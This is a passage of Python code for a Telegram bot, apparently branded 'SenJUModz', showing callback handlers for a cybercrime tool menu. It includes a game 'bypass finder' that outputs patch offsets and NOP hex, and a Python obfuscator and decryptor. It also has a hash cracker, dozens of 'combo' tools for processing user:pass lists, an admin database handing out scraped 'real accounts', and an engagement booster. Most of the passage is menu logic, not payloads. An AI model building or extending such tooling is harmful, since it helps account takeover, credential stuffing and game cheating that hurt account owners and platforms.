            await safe_send_document(query.message, bio, f"FIND ALL OFFSETS\nGame: {byp_game} v{byp_ver}\nLib: {byp_lib}\nTypes scanned: {len(BYPASS_TYPES)-1}\nTotal offsets: {len(all_results)}")
            await _render_menu(query.message, context, edit=False); return

        # Normal type — show quantity keyboard
        qty_btns = [
            [InlineKeyboardButton("50",    callback_data='BYP_QTY_50'),
             InlineKeyboardButton("100",   callback_data='BYP_QTY_100'),
             InlineKeyboardButton("500",   callback_data='BYP_QTY_500')],
            [InlineKeyboardButton("1K",    callback_data='BYP_QTY_1000'),
             InlineKeyboardButton("5K",    callback_data='BYP_QTY_5000'),
             InlineKeyboardButton("10K",   callback_data='BYP_QTY_10000')],
            [InlineKeyboardButton("50K",   callback_data='BYP_QTY_50000'),
             InlineKeyboardButton("100K",  callback_data='BYP_QTY_100000'),
             InlineKeyboardButton("500K",  callback_data='BYP_QTY_500000')],
            [InlineKeyboardButton("1M",    callback_data='BYP_QTY_1000000')],
            [InlineKeyboardButton("Custom Amount", callback_data='BYP_QTY_CUSTOM')],
            [InlineKeyboardButton("« Back", callback_data=f'BYP_LIB_{byp_lib}')],
        ]
        hex_preview = BYPASS_HEX_DB.get(byp_type, "1F 20 03 D5")
        await query.message.edit_text(
            f"BYPASS FINDER\n{DIV2}\n"
            f"Game    : {byp_game}\n"
            f"Version : {byp_ver}\n"
            f"Library : {byp_lib}\n"
            f"Type    : {byp_type}\n"
            f"Hex     : {hex_preview}\n{DIV2}\n"
            f"Select output line count (0-1,000,000):",
            reply_markup=InlineKeyboardMarkup(qty_btns), parse_mode='Markdown'); return

    if data.startswith("BYP_QTY_"):
        qty_str = data.split("BYP_QTY_")[1]
        if qty_str == "CUSTOM":
            context.user_data['wait_bypass_qty'] = True
            await query.message.edit_text(
                f"BYPASS FINDER\n{DIV2}\n"
                f"Send custom amount (1 - 1000000):",
                parse_mode='Markdown'); return
        qty = int(qty_str)
        await _run_bypass_generation(query, context, qty); return

    # ── DECRYPTOR TOOL ────────────────────────────────────────────────────
    if data == "TOOL_DECRYPT":
        btns = [
            [InlineKeyboardButton("📤 Upload .py/.txt File",  callback_data='DEC_FILE')],
            [InlineKeyboardButton("✏️ Paste Encoded Text",    callback_data='DEC_TEXT')],
            [InlineKeyboardButton("🔑 Set Password (optional)", callback_data='DEC_SETPW')],
            [InlineKeyboardButton("« Back",                    callback_data='TOOL_MORE')],
        ]
        pw_status = context.user_data.get('decrypt_pw', None)
        pw_line = f"🔑 Current password: `{pw_status}`" if pw_status else "🔑 No password set (auto-detect)"
        await query.message.edit_text(
            f"╔══════════════════════════╗\n║  🔑  UNIVERSAL DECRYPTOR V2\n╚══════════════════════════╝\n{DIV2}\n"
            f"🔓 *Decryption Methods:*\n"
            f"• marshal, zlib, gzip, lzma chains\n"
            f"• base64/32/16/85, hex string, URL encoding\n"
            f"• exec/eval wrappers, char-list arrays\n"
            f"• XOR brute-force (all 255 keys)\n"
            f"• ROT1-ROT25 brute-force\n"
            f"• AES-ECB/CBC with 20+ common keys\n"
            f"• Password-based decrypt (XOR+AES auto)\n"
            f"• Auto-detects passwords from source code\n"
            f"• Wordlist: {len(_COMMON_PASSWORDS)} common passwords\n"
            f"{DIV2}\n{pw_line}\n{DIV2}\n"
            f"Choose input method:",
            reply_markup=InlineKeyboardMarkup(btns), parse_mode='Markdown'); return

    if data == "DEC_SETPW":
        context.user_data['wait_decrypt_pw'] = True
        await query.message.edit_text(
            f"🔑 *Set Decryption Password*\n{DIV2}\n"
            f"📝 Send the password/key to use for decryption:\n"
            f"_(Leave blank to clear — send_ `clear` _to reset)_",
            parse_mode='Markdown'); return

    if data == "DEC_FILE":
        context.user_data.update({'wait_tool_file': True, 'tool_type': 'TOOL_DECRYPT'})
        pw = context.user_data.get('decrypt_pw', None)
        pw_note = f"🔑 Using password: `{pw}`" if pw else "🔑 Auto-detecting password"
        await query.message.edit_text(
            f"🔑 *Decryptor — File Mode*\n{DIV2}\n"
            f"{pw_note}\n\n"
            f"📤 Upload your `.py` or `.txt` obfuscated file now.",
            parse_mode='Markdown'); return

    if data == "DEC_TEXT":
        context.user_data['wait_decrypt_text'] = True
        pw = context.user_data.get('decrypt_pw', None)
        pw_note = f"🔑 Using password: `{pw}`" if pw else "🔑 Auto-detecting password"
        await query.message.edit_text(
            f"🔑 *Decryptor — Text Mode*\n{DIV2}\n"
            f"{pw_note}\n\n"
            f"📝 Paste the encoded/obfuscated code now:",
            parse_mode='Markdown'); return

    # ── ENCODE / OBFUSCATE ────────────────────────────────────────────────
    if data == "TOOL_ENCODE":
        btns = [
            [InlineKeyboardButton("1  Marshal",              callback_data='ENC_OPT_1'),
             InlineKeyboardButton("5  Base64",               callback_data='ENC_OPT_5')],
            [InlineKeyboardButton("10 Zlib+B64",             callback_data='ENC_OPT_10'),
             InlineKeyboardButton("17 Mar+Zlib",             callback_data='ENC_OPT_17')],
            [InlineKeyboardButton("22 Mar+B64",              callback_data='ENC_OPT_22'),
             InlineKeyboardButton("25 Mar+Zlib+B64",         callback_data='ENC_OPT_25')],
            [InlineKeyboardButton("34 Mar+Zlib+Lzma+B64",   callback_data='ENC_OPT_34'),
             InlineKeyboardButton("40 Full Stack",           callback_data='ENC_OPT_40')],
            [InlineKeyboardButton("41 Simple Encode",        callback_data='ENC_OPT_41')],
            [InlineKeyboardButton("« Back",                  callback_data='TOOL_MORE')],
        ]
        await query.message.edit_text(
            f"╔══════════════════════════╗\n║  🗜  ENCODE / OBFUSCATE\n╚══════════════════════════╝\n{DIV2}\n"
            f"Encodes Python scripts using marshal+zlib+lzma+gzip+b64\n"
            f"Choose encoding strength:",
            reply_markup=InlineKeyboardMarkup(btns), parse_mode='Markdown'); return

    if data.startswith("ENC_OPT_"):
        enc_opt = int(data.split("ENC_OPT_")[1])
        context.user_data.update({'enc_option': enc_opt, 'wait_tool_file': True, 'tool_type': 'TOOL_ENCODE'})
        enc_names = {
            1:"Marshal", 5:"Base64", 10:"Zlib+B64", 17:"Marshal+Zlib",
            22:"Marshal+B64", 25:"Marshal+Zlib+B64", 34:"Marshal+Zlib+Lzma+B64",
            40:"Full Stack (Mar+Zlib+Lzma+Gzip+B64)", 41:"Simple Encode",
        }
        await query.message.edit_text(
            f"🗜 *Encode: {enc_names.get(enc_opt, str(enc_opt))}*\n{DIV2}\n"
            f"📤 Upload your `.py` source file now.",
            parse_mode='Markdown'); return

    # ── HASH CRACKER ──────────────────────────────────────────────────────
    if data == "TOOL_HASH":
        context.user_data['wait_hash_input'] = True
        await query.message.edit_text(
            f"╔══════════════════════════╗\n║  📋  HASH CRACKER\n╚══════════════════════════╝\n{DIV2}\n"
            f"Send a hash to crack. Supported:\n"
            f"• MD5 (32 chars)\n"
            f"• SHA1 (40 chars)\n"
            f"• SHA256 (64 chars)\n"
            f"• SHA512 (128 chars)\n"
            f"• bcrypt / custom\n{DIV2}\n"
            f"📝 Paste hash now:",
            parse_mode='Markdown'); return

    # ── IP LOOKUP ─────────────────────────────────────────────────────────
    if data == "TOOL_IPLOOKUP":
        context.user_data['wait_ip_input'] = True
        await query.message.edit_text(
            f"╔══════════════════════════╗\n║  🌐  IP LOOKUP\n╚══════════════════════════╝\n{DIV2}\n"
            f"Send an IP address or domain:\n"
            f"_Examples:_ `8.8.8.8` | `google.com`",
            parse_mode='Markdown'); return

    # ── BASE CONVERTER ────────────────────────────────────────────────────
    if data == "TOOL_BASECONV":
        context.user_data['wait_baseconv_input'] = True
        await query.message.edit_text(
            f"╔══════════════════════════╗\n║  🔢  BASE CONVERTER\n╚══════════════════════════╝\n{DIV2}\n"
            f"Send any value — auto-detects base:\n"
            f"• `0x1F3A` → hex\n"
            f"• `0b11011` → binary\n"
            f"• `01755` → octal\n"
            f"• `6970` → decimal\n"
            f"• `SGVsbG8=` → base64",
            parse_mode='Markdown'); return

    # ── Simple file-tool triggers (no file needed, redirect to prompt) ────
    _ALL_FILE_TOOLS = {
        # Page 1 existing tools
        "TOOL_EMAIL":       "Email Extractor",
        "TOOL_PASSFILTER":  "Password Strength Filter",
        "TOOL_FMTCONV":     "Format Converter",
        "TOOL_COUNT":       "Line Counter",
        "TOOL_KWFILTER":    "Keyword Filter",
        "TOOL_SORT":        "Combo Sorter",
        "TOOL_MERGE":       "Combo Merger",
        "TOOL_ARRANGE":     "Account Arranger",
        "TOOL_SPLIT":       "Combo Splitter",
        "TOOL_CLEAN":       "Combo Cleaner",
        "TOOL_SHUFFLE":     "Line Shuffler",
        "TOOL_DEDUP":       "Dupe Remover",
        "TOOL_LIMIT":       "Line Limiter",
        "TOOL_REGEX":       "Regex Filter",
        "TOOL_CASECONV":    "Text Case Convert",
        "TOOL_STATS":       "Combo Stats",
        "TOOL_COLUMN":      "Column Extractor",
        "TOOL_SWAP":        "User:Pass Swap",
        "TOOL_URLDEC":      "URL Decoder",
        "TOOL_DUPCNT":      "Dupe Counter",
        "TOOL_VALIDATE":    "Combo Validator",
        "TOOL_AFFIX":       "Line Prefix/Suffix",
        # Page 2 new tools
        "TOOL_TRIMMER":     "Line Trimmer",
        "TOOL_RMBLANK":     "Blank Line Remover",
        "TOOL_REVERSE":     "Line Reverse",
        "TOOL_CHARCNT":     "Character Counter",
        "TOOL_WORDCNT":     "Word Counter",
        "TOOL_REPLACE":     "Line Replace",
        "TOOL_EXTRACT_USER":"Extract Usernames",
        "TOOL_EXTRACT_PASS":"Extract Passwords",
        "TOOL_EXTRACT_EMAIL":"Extract Emails",
        "TOOL_EXTRACT_NUM": "Extract Numbers",
        "TOOL_EXTRACT_URL": "Extract URLs",
        "TOOL_EXTRACT_IP":  "Extract IPs",
        "TOOL_ADDNUM":      "Add Line Numbers",
        "TOOL_RMNUM":       "Remove Line Numbers",
        "TOOL_TRUNCATE":    "Truncate Lines",
        "TOOL_PAD":         "Pad Lines",
        "TOOL_MD5":         "MD5 Hasher",
        "TOOL_SHA1":        "SHA1 Hasher",
        "TOOL_SHA256":      "SHA256 Hasher",
        "TOOL_SHA512":      "SHA512 Hasher",
        "TOOL_B64ENC":      "Base64 Encode",
        "TOOL_B64DEC":      "Base64 Decode",
        "TOOL_HEXENC":      "Hex Encode",
        "TOOL_HEXDEC":      "Hex Decode",
        "TOOL_ROT13":       "ROT13",
        "TOOL_URLENC":      "URL Encode",
        "TOOL_XOR":         "XOR Cipher",
        "TOOL_CAESAR":      "Caesar Cipher",
        # Page 3 new tools
        "TOOL_COMPARE":     "Combo Compare",
        "TOOL_INTERSECT":   "Combo Intersect",
        "TOOL_DIFF":        "Combo Diff",
        "TOOL_UNION":       "Combo Union",
        "TOOL_SAMPLE":      "Line Sampler",
        "TOOL_RANGE":       "Line Range Picker",
        "TOOL_COL2TAB":     "Colon to Tab",
        "TOOL_TAB2COL":     "Tab to Colon",
        "TOOL_SEMICOL":     "Semicolon Splitter",
        "TOOL_PIPE":        "Pipe Splitter",
        "TOOL_CSV2COMBO":   "CSV to Combo",
        "TOOL_COMBO2CSV":   "Combo to CSV",
        "TOOL_JSON":        "JSON Extractor",
        "TOOL_XML":         "XML Extractor",
        "TOOL_PASSSTRENGTH":"Pass Strength Analyzer",
        "TOOL_EMAILVAL":    "Email Validator",
        "TOOL_AUDIT":       "Account Audit",
        "TOOL_LEAKCHECK":   "Leak Check (Local)",
        "TOOL_TOPDOM":      "Top Domains",
        "TOOL_TOPPASS":     "Top Passwords",
        "TOOL_TOPUSER":     "Top Usernames",
        "TOOL_HEATMAP":     "Line Length Heatmap",
        "TOOL_UUID":        "UUID Generator",
        "TOOL_RANDLINE":    "Random Line Picker",
        "TOOL_FILESIZE":    "File Size Estimator",
        "TOOL_BATCHB64":    "Batch Base64 Encode",
        "TOOL_BATCHMD5":    "Batch MD5",
        "TOOL_WRAP":        "Line Wrap",
        "TOOL_COMMENT":     "Comment Adder",
        # Stubs for network tools (show info message)
        "TOOL_PING":        "Ping Checker",
        "TOOL_PORT":        "Port Scanner",
        "TOOL_DNS":         "DNS Lookup",
        "TOOL_WHOIS":       "WHOIS Lookup",
        "TOOL_IPLOOKUP":    "IP Lookup",
        "TOOL_DOMAIN":      "Domain Checker",
        "TOOL_RENAME":      "Batch Rename",
        "TOOL_SMARTSPLIT":  "Smart Splitter",
        "TOOL_GENPASS":     "Pass Generator",
        "TOOL_TIMESTAMP":   "Timestamp Tool",
    }
    # Network/lookup tools that take text input instead of file
    _TEXT_INPUT_TOOLS = {"TOOL_PING","TOOL_PORT","TOOL_DNS","TOOL_WHOIS",
                          "TOOL_IPLOOKUP","TOOL_DOMAIN","TOOL_GENPASS",
                          "TOOL_TIMESTAMP","TOOL_BASECONV"}

    if data in _ALL_FILE_TOOLS:
        tool_lbl = _ALL_FILE_TOOLS[data]
        context.user_data['wait_tool_file'] = True
        context.user_data['tool_type'] = data
        if data in _TEXT_INPUT_TOOLS:
            # These don't need a file
            await query.message.edit_text(
                f"[ {tool_lbl.upper()} ]\n{DIV2}\n"
                f"Send text/data to process:",
                parse_mode='Markdown'); return
        await query.message.edit_text(
            f"[ {tool_lbl.upper()} ]\n{DIV2}\n"
            f"Upload your .txt combo file now.\n"
            f"Max: Unlimited lines (streams efficiently).",
            parse_mode='Markdown'); return

    # ── DB MANAGER ────────────────────────────────────────────────────────
    if data == "TOOL_DB":
        if not is_admin(uid):
            await query.message.edit_text(
                f"🔒 *DB Manager — Admin Only*\n{DIV}\nContact {FEEDBACK_TAG}", parse_mode='Markdown'); return
        st = _acct_db.stats()
        await query.message.edit_text(
            f"╔══════════════════════════╗\n║  🗄  DB MANAGER\n╚══════════════════════════╝\n{DIV2}\n"
            f"📊 Total: `{st['total']:,}`  Unused: `{st['unused']:,}`\n"
            f"💾 Size: `{fmt_size(st['db_size'])}`\n{DIV2}\n"
            f"Choose action:",
            reply_markup=db_manager_keyboard(), parse_mode='Markdown'); return

    if data == "DB_STATS":
        st = _acct_db.stats()
        game_lines = "\n".join([f"  {GAME_ICONS.get(g,'🎮')} `{g}` — `{c:,}`"
                                  for g, c in list(st["by_game"].items())[:15]] or ["  (empty)"])
        await query.message.edit_text(
            f"╔══════════════════════════╗\n║  📊  DATABASE STATS\n╚══════════════════════════╝\n{DIV2}\n"
            f"📊 Total:   `{st['total']:,}`\n"
            f"✅ Unused:  `{st['unused']:,}`\n"
            f"✔️ Used:    `{st['used']:,}`\n"
            f"💾 Size:   `{fmt_size(st['db_size'])}`\n"
            f"{DIV2}\n🎮 *By Game:*\n{game_lines}",
            reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("« Back", callback_data='TOOL_DB')]]),
            parse_mode='Markdown'); return

    if data == "DB_PURGE":
        if not is_admin(uid): return
        cnt = _acct_db.purge_used()
        await query.message.edit_text(
            f"🗑 *Purged `{cnt:,}` used accounts.*",
            reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("« Back", callback_data='TOOL_DB')]]),
            parse_mode='Markdown'); return

    if data == "DB_DEDUP":
        if not is_admin(uid): return
        await query.message.edit_text("🔄 *Running dedup...*", parse_mode='Markdown')
        loop = asyncio.get_event_loop()
        cnt  = await loop.run_in_executor(None, _acct_db.dedup)
        await query.message.edit_text(
            f"✅ *Dedup done.* Removed `{cnt:,}` duplicates.",
            reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("« Back", callback_data='TOOL_DB')]]),
            parse_mode='Markdown'); return

    if data == "DB_ADD":
        if not is_admin(uid): return
        context.user_data.update({'wait_adddb': True, 'adddb_game': 'GENERAL'})
        await query.message.edit_text(
            f"📥 *Add Accounts to Database*\n{DIV2}\n"
            f"📎 Upload `.txt` file now.\n"
            f"_Format: one `user:pass` per line_\n"
            f"_Supports 500M+ lines (streamed)_",
            parse_mode='Markdown'); return

    # ── FILE TOOLS ────────────────────────────────────────────────────────
    if data in ("TOOL_SPLIT","TOOL_CLEAN","TOOL_SHUFFLE","TOOL_DEDUP","TOOL_MERGE","TOOL_LIMIT"):
        tool_labels = {
            "TOOL_SPLIT":   ("COMBO SPLITTER",  "Split file into equal parts. Upload .txt file."),
            "TOOL_CLEAN":   ("COMBO CLEANER",   "Remove blank/invalid lines. Upload .txt file."),
            "TOOL_SHUFFLE": ("LINE SHUFFLER",   "Randomly shuffle all lines. Upload .txt file."),
            "TOOL_DEDUP":   ("DUPE REMOVER",    "Remove duplicate lines. Upload .txt file."),
            "TOOL_MERGE":   ("COMBO MERGER",    "Upload multiple .txt files to merge."),
            "TOOL_LIMIT":   ("LINE LIMITER",    "Keep only N lines. Upload .txt file."),
        }
        label, desc = tool_labels[data]
        context.user_data.update({
            'wait_tool_file': True,
            'tool_type': data,
            'tool_files': [],
        })
        await query.message.edit_text(
            f"╔══════════════════════════╗\n║  {label}\n╚══════════════════════════╝\n{DIV2}\n"
            f"📎 {desc}",
            parse_mode='Markdown'); return

    # ── BOOSTER ───────────────────────────────────────────────────────────
    if data == "TOOL_BOOSTER":
        if not is_admin(uid):
            await query.message.edit_text(
                f"🔒 *Booster — Admin Only*\n{DIV}\nContact {FEEDBACK_TAG}", parse_mode='Markdown'); return
        await query.message.edit_text(
            f"╔══════════════════════════╗\n║  🚀  BOOSTER TOOLS\n╚══════════════════════════╝\n{DIV2}\nChoose platform:",
            reply_markup=booster_platform_keyboard(), parse_mode='Markdown'); return

    if data.startswith("BOOST_PLATFORM_"):
        pcode = data.split("BOOST_PLATFORM_")[1]
        context.user_data['boost_platform'] = pcode
        await query.message.edit_text(
            f"🚀 *{PNAME_MAP.get(pcode,pcode)} Booster*\n{DIV2}\nChoose boost type:",
            reply_markup=booster_type_keyboard(pcode), parse_mode='Markdown'); return

    if data.startswith("BOOST_TYPE_"):
        parts = data.split("_", 3)
        pcode = parts[2]; btype = parts[3].replace("_"," ")
        context.user_data.update({'boost_platform': pcode, 'boost_type': btype})
        await query.message.edit_text(
            f"🚀 *{PNAME_MAP.get(pcode,pcode)} — {btype}*\n{DIV2}\nChoose amount:",
            reply_markup=booster_amount_keyboard(pcode, btype.replace(" ","_")), parse_mode='Markdown'); return

    if data.startswith("BOOST_AMT_"):
        stripped = data[len("BOOST_AMT_"):]
        parts2   = stripped.rsplit("_", 1)
        pcode_type = parts2[0]; amt_label = parts2[1]
        pcode = pcode_type.split("_")[0]
        btype = pcode_type[len(pcode)+1:].replace("_"," ")
        context.user_data.update({
            'boost_platform': pcode, 'boost_type': btype,
            'boost_amt': amt_label, 'wait_boost_target': True,
            'wait_amt': False, 'wait_search': False})
        await query.message.edit_text(
            f"🚀 *{PNAME_MAP.get(pcode,pcode)} — {btype} — {amt_label}*\n{DIV2}\n"
            f"📝 Send the *target* (username, URL, or link):", parse_mode='Markdown'); return

    # ── Search ────────────────────────────────────────────────────────────
    if data == "SVC_SEARCH":
        context.user_data.update({'wait_search': True, 'wait_search_amt': False, 'wait_amt': False})
        db_st = _acct_db.stats()
        db_note = (f"\n🗄 *DB has `{db_st['unused']:,}` real accounts!*"
                   if db_st['unused'] > 0 else "\n⚠️ DB empty — add accounts via 🗄 DB Manager first")
        pkg_list = "\n".join([f"  • `{p}`" for p in PACKAGE_KEYWORDS])
        lim = "⚡ Unlimited (Admin — Millisecond Speed)" if is_admin(uid) else f"Max {USER_SEARCH_LIMIT} lines"
        await query.message.edit_text(
            f"╔══════════════════════════╗\n║  🔍  ACCOUNT SEARCH\n╚══════════════════════════╝\n"
            f"{DIV2}\n📊 Limit: {lim}{db_note}\n\nType any keyword:\n{pkg_list}", parse_mode='Markdown'); return

    if data == "SRCHAMT_CUSTOM":
        context.user_data['wait_custom_search'] = True
        await query.message.edit_text(
            f"🔍 *Custom Amount*\n{DIV2}\n"
            f"📝 Type number (1 – {'1,000,000' if is_admin(uid) else str(USER_SEARCH_LIMIT)}):",
            parse_mode='Markdown'); return

    if data.startswith("SRCHAMT_"):
        raw_amt  = data.split("_")[1]
        keyword  = context.user_data.get('search_keyword','')
        if not keyword:
            await query.message.edit_text("❌ No keyword. Please start over."); return
        amt = int(raw_amt)
        if not is_admin(uid) and amt > USER_SEARCH_LIMIT:
            amt = USER_SEARCH_LIMIT
        # 5M cap for admin
        ADMIN_HARD_CAP = 5_000_000
        if is_admin(uid) and amt > ADMIN_HARD_CAP:
            amt = ADMIN_HARD_CAP
        game = context.user_data.get('checker_game', None)
        await query.message.edit_text(
            f"🔍 *Searching {amt:,} real accounts...*\n"
            f"Keyword: `{keyword}`\n"
            f"_Scanning DB → scraping real sources..._",
            parse_mode='Markdown')
        loop = asyncio.get_event_loop()
        t0 = time.perf_counter()
        lines, elapsed_ms = await loop.run_in_executor(
            None, lambda: generate_search_lines(keyword, amt, game=game))
        t1 = time.perf_counter()
        if not lines:
            await query.message.edit_text(
                f"⚠️ *No real accounts found*\n"
                f"Keyword: `{keyword}`\n{DIV2}\n"
                f"💡 *Tips:*\n"
                f"• Add real accounts via 🗄 DB Manager → Add File\n"
                f"• Try a different keyword (`gmail`, `garena`, `codm`)\n"
                f"• Use 🎮 Real Game Accounts for game-specific scraping\n{DIV2}\n"
                f"👤 {FEEDBACK_TAG}",
                parse_mode='Markdown')
            context.user_data.update({'wait_search_amt': False, 'search_keyword': ''})
            return
        SEP = "=" * 60
        now = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        hdr = (f"{SEP}\n  SENJU REAL ACCOUNT SEARCH\n"
               f"  Keyword  : {keyword}\n"
               f"  Found    : {len(lines):,}\n"
               f"  Requested: {amt:,}\n"
               f"  Date     : {now}\n"
               f"  @SenJUModz | t.me/SenjUChannel\n"
               f"{SEP}\n\n")
        f_obj = io.BytesIO((hdr + "\n".join(lines)).encode())
        f_obj.name = f"PREMIUM_ACCOUNTS_{keyword.replace(' ','_')}_{len(lines)}.txt"
        ms_per = elapsed_ms / len(lines) if lines else 0
        found_pct = min(100, int(len(lines) / max(amt, 1) * 100))
        cap = (
            f"╔══════════════════════════╗\n║  ✅  REAL ACCOUNTS FOUND\n╚══════════════════════════╝\n{DIV2}\n"
            f"🔍 Keyword: `{keyword}`\n"
            f"📄 Found:   `{len(lines):,}` / `{amt:,}` ({found_pct}%)\n"
            f"🌐 Source:  Real DB + web scraping\n"
            f"⚡ Speed:   `{ms_per:.4f}ms/line`\n"
            f"🕐 Time:    `{elapsed_ms:.1f}ms`\n{DIV2}\n"
            f"👤 {FEEDBACK_TAG} | 📢 {CHANNEL_LINK}"
        )
        await query.message.reply_document(document=f_obj, caption=cap, parse_mode='Markdown')
        context.user_data.update({'wait_search_amt': False, 'search_keyword': ''})
        # Auto-show menu — no /start needed
        await show_service_menu(update)
        return

    # ── Service / mode ────────────────────────────────────────────────────
    if data.startswith("SVC_"):
        context.user_data['svc'] = data.split("_")[1]
        context.user_data.update({'wait_search': False, 'wait_search_amt': False})
        btns = [
            [InlineKeyboardButton("👤 Username:Pass",    callback_data='MODE_USERNAME')],
            [InlineKeyboardButton("📧 Gmail/Email:Pass", callback_data='MODE_EMAIL')],
            [InlineKeyboardButton("🗂 From DB (Real)",   callback_data='MODE_DB')],
            [InlineKeyboardButton("« Back",              callback_data='BACK_MENU')],
        ]
        await query.message.edit_text(
            f"📂 *SELECT FORMAT*\n{DIV2}\nChoose output format:",
            reply_markup=InlineKeyboardMarkup(btns), parse_mode='Markdown')

    elif data == "MODE_DB":
        context.user_data['mode'] = 'DB'
        context.user_data.update({'wait_amt': True, 'wait_search': False, 'wait_search_amt': False})
        db_st = _acct_db.stats()
        svc = context.user_data.get('svc', 'GEN')
        await query.message.edit_text(
            f"🗄 *From Database — {svc}*\n{DIV2}\n"
            f"✅ `{db_st['unused']:,}` accounts available\n\n"
            f"🔢 How many lines? (max `{min(db_st['unused'], 100_000):,}`):", parse_mode='Markdown')

    elif data.startswith("MODE_"):
        context.user_data['mode'] = data.split("_")[1]
        context.user_data.update({'wait_amt': True, 'wait_search': False, 'wait_search_amt': False})
        cd = cooldown_remaining(uid)
        if cd > 0:
            await query.message.edit_text(
                f"⏳ *Cooldown Active*\n{DIV2}\nWait `{cd}s` before next generation.", parse_mode='Markdown')
            context.user_data['wait_amt'] = False
        else:
            await query.message.edit_text(
                f"🔢 *HOW MANY LINES?*\n{DIV2}\nType a number (max `100,000`):", parse_mode='Markdown')

    # ╔══════════════════════════════════════════════════════════════╗
    # ║           ALL FILE-PROCESSING TOOLS — FULLY WORKING         ║
    # ╚══════════════════════════════════════════════════════════════╝
    # All tools below: upload a .txt file → process → send result

    # ── Helper: ask for file upload ─────────────────────────────────────
    _FILE_TOOL_DESC = {
        # Combo tools
        "TOOL_MERGE":        ("📂 COMBO MERGER",        "Upload 2+ .txt files (send one by one). Type DONE when finished."),
        "TOOL_SPLIT":        ("✂️ COMBO SPLITTER",       "Upload .txt file to split into chunks. Then type chunk size (e.g. 1000)."),
        "TOOL_CLEAN":        ("🧹 COMBO CLEANER",        "Upload .txt file — removes blanks, dupes, invalid lines."),
        "TOOL_DEDUP":        ("🗑 DUPE REMOVER",         "Upload .txt file — keeps only unique lines."),
        "TOOL_SHUFFLE":      ("🔀 LINE SHUFFLER",        "Upload .txt file — randomizes line order."),
        "TOOL_SORT":         ("🔢 COMBO SORTER",         "Upload .txt file — sorts A→Z."),
        "TOOL_REVERSE":      ("🔄 LINE REVERSE",         "Upload .txt file — reverses line order."),
        "TOOL_LIMIT":        ("✂️ LINE LIMITER",         "Upload .txt file then type max line count."),
        "TOOL_COUNT":        ("🔢 LINE COUNTER",         "Upload .txt file — counts lines, dupes, valid accounts."),
        "TOOL_STATS":        ("📊 COMBO STATS",          "Upload .txt file — shows full statistics."),
        "TOOL_EMAIL":        ("📧 EMAIL EXTRACTOR",      "Upload .txt file — extracts all email addresses."),
        "TOOL_EXTRACT_USER": ("👤 EXTRACT USERNAMES",    "Upload .txt file — extracts usernames from user:pass lines."),
        "TOOL_EXTRACT_PASS": ("🔑 EXTRACT PASSWORDS",    "Upload .txt file — extracts passwords from user:pass lines."),
        "TOOL_EXTRACT_EMAIL":("📧 EXTRACT EMAILS",       "Upload .txt file — extracts emails from combos."),
        "TOOL_EXTRACT_NUM":  ("🔢 EXTRACT NUMBERS",      "Upload .txt file — extracts all numeric sequences."),
        "TOOL_EXTRACT_URL":  ("🔗 EXTRACT URLS",         "Upload .txt file — extracts all URLs/links."),
        "TOOL_EXTRACT_IP":   ("🌐 EXTRACT IPs",          "Upload .txt file — extracts all IP addresses."),
        "TOOL_REPLACE":      ("✏️ LINE REPLACE",         "Upload .txt file then type: OLD_TEXT|NEW_TEXT"),
        "TOOL_KWFILTER":     ("🔎 KEYWORD FILTER",       "Upload .txt file then type keyword to keep matching lines."),
        "TOOL_REGEX":        ("⚙️ REGEX FILTER",         "Upload .txt file then type regex pattern."),
        "TOOL_PASSFILTER":   ("🔑 PASS FILTER",          "Upload .txt file — keeps only lines with passwords 8+ chars."),
        "TOOL_PASSSTRENGTH": ("💪 PASS STRENGTH",        "Upload .txt file — rates password strength of each line."),
        "TOOL_FMTCONV":      ("🔄 FORMAT CONVERT",       "Upload .txt file then type format: UP (user:pass), EU (email:user), etc."),
        "TOOL_SWAP":         ("🔄 USER:PASS SWAP",       "Upload .txt file — swaps user and pass in each combo."),
        "TOOL_COLUMN":       ("📋 COLUMN EXTRACTOR",     "Upload .txt file then type column number (1, 2, 3...) and delimiter."),
        "TOOL_VALIDATE":     ("✅ COMBO VALIDATOR",      "Upload .txt file — validates user:pass format."),
        "TOOL_AFFIX":        ("✏️ LINE PREFIX/SUFFIX",   "Upload .txt file then type: PREFIX|SUFFIX (leave blank to skip)."),
        "TOOL_TRIMMER":      ("✂️ LINE TRIMMER",         "Upload .txt file — trims whitespace from all lines."),
        "TOOL_RMBLANK":      ("🗑 BLANK LINE REMOVER",   "Upload .txt file — removes all blank/empty lines."),
        "TOOL_ADDNUM":       ("🔢 ADD LINE NUMBERS",     "Upload .txt file — adds line numbers (1. line...)."),
        "TOOL_RMNUM":        ("🗑 REMOVE LINE NUMBERS",  "Upload .txt file — removes leading numbers from lines."),
        "TOOL_TRUNCATE":     ("✂️ TRUNCATE LINES",       "Upload .txt file then type max chars per line."),
        "TOOL_PAD":          ("⬜ PAD LINES",            "Upload .txt file then type target line length."),
        "TOOL_WORDCNT":      ("🔢 WORD COUNTER",         "Upload .txt file — counts words in each line."),
        "TOOL_CHARCNT":      ("🔢 CHAR COUNTER",         "Upload .txt file — counts characters per line."),
        "TOOL_COMPARE":      ("⚖️ COMBO COMPARE",        "Upload 2 .txt files one by one. Type DONE when finished."),
        "TOOL_INTERSECT":    ("🔗 COMBO INTERSECT",      "Upload 2 .txt files — keeps lines present in BOTH."),
        "TOOL_DIFF":         ("📊 COMBO DIFF",           "Upload 2 .txt files — shows lines unique to each file."),
        "TOOL_UNION":        ("🔗 COMBO UNION",          "Upload 2 .txt files — merges keeping all unique lines."),
        "TOOL_SMARTSPLIT":   ("⚡ SMART SPLITTER",       "Upload .txt file — splits by type: hits/frees/bads."),
        "TOOL_RENAME":       ("✏️ BATCH RENAME",         "Upload .txt file then type new filename prefix."),
        "TOOL_SAMPLE":       ("🎲 LINE SAMPLER",         "Upload .txt file then type sample size."),
        "TOOL_RANGE":        ("✂️ LINE RANGE PICKER",    "Upload .txt file then type range (e.g. 100-500)."),
        "TOOL_COL2TAB":      ("🔄 COLON TO TAB",         "Upload .txt file — converts colon delimiters to tabs."),
        "TOOL_TAB2COL":      ("🔄 TAB TO COLON",         "Upload .txt file — converts tabs to colons."),
        "TOOL_SEMICOL":      ("🔄 SEMICOLON SPLITTER",   "Upload .txt file — splits semicolon-delimited data."),
        "TOOL_PIPE":         ("🔄 PIPE SPLITTER",        "Upload .txt file — splits pipe-delimited data to colon format."),
        "TOOL_CSV2COMBO":    ("📋 CSV TO COMBO",         "Upload .csv file — converts to user:pass format."),
